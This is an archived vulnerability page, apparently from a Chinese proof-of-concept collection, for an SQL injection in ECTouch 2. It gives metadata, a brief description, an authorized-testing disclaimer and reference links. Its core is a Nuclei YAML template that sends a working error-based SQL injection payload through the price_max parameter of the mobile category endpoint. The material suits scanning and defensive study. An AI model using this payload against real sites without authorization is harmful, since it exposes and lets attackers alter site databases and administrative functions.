---
title: 'etouch-v2-sqli: ECTouch 2 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ECTouch 2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/etouch-v2-sqli.yaml
biupoc_url: https://poc.biu.life/ti/kB4PqQZfliOvs_dfIIsXkswkKPhvjDib4shxy8qDcjhPaS2vmipKJ3Nh8DDQh8m8LJCFvEz3WDlBJV56VJ30
references:
- https://github.com/advisories/GHSA-cwpx-h68q-f42j
- https://pentest-tools.com/vulnerabilities-exploits/ectouch-v2-sql-injection_23712
- https://dbugs.ptsecurity.com/vulnerability/PT-2023-27022
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2023/CVE-2023-39560.yaml
- https://cve.imfht.com/poc_detail/9055b2e3e7535ea8d4c8709fb8e5827990d6edf8?lang=en
- https://github.com/Elsfa7-110/kenzer-templates
- https://blog.csdn.net/xiru9972/article/details/115169009
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://nvd.nist.gov/vuln/detail/CVE-2023-39560
---

# etouch-v2-sqli: ECTouch 2 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kB4PqQZfliOvs_dfIIsXkswkKPhvjDib4shxy8qDcjhPaS2vmipKJ3Nh8DDQh8m8LJCFvEz3WDlBJV56VJ30) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ECTouch 2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ECTouch 2 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: etouch-v2-sqli

info:
  name: ECTouch 2 - SQL Injection
  author: princechaddha
  severity: critical
  description: ECTouch 2 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://github.com/mstxq17/CodeCheck/
    - https://www.anquanke.com/post/id/168991
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: etouch,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/upload/mobile/index.php?c=category&a=asynclist&price_max=1.0%20AND%20(SELECT%201%20FROM(SELECT%20COUNT(*),CONCAT(0x7e,md5({{num}}),0x7e,FLOOR(RAND(0)*2))x%20FROM%20INFORMATION_SCHEMA.CHARACTER_SETS%20GROUP%20BY%20x)a)''"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '{{md5({{num}})}}'
        part: body
# digest: 4b0a004830460221009b3e7c0596e2dcd0afbaeb205392bc778fb9987aca31f5a51df6ef93fc83277c022100b4f03efd1d5b7c895eefdf6d868805b4b87b7b2f7e7e490388157580888046ee:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_etouch-v2-sqli-ectouch-2-sql-injection.yaml`](../../pocs/2025/2025_etouch-v2-sqli-ectouch-2-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/etouch-v2-sqli.yaml
- https://github.com/advisories/GHSA-cwpx-h68q-f42j
- https://pentest-tools.com/vulnerabilities-exploits/ectouch-v2-sql-injection_23712
- https://dbugs.ptsecurity.com/vulnerability/PT-2023-27022
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2023/CVE-2023-39560.yaml
- https://cve.imfht.com/poc_detail/9055b2e3e7535ea8d4c8709fb8e5827990d6edf8?lang=en
- https://github.com/Elsfa7-110/kenzer-templates
- https://blog.csdn.net/xiru9972/article/details/115169009
- https://github.com/0xmaximus/final_freaking_nuclei_templates
- https://nvd.nist.gov/vuln/detail/CVE-2023-39560
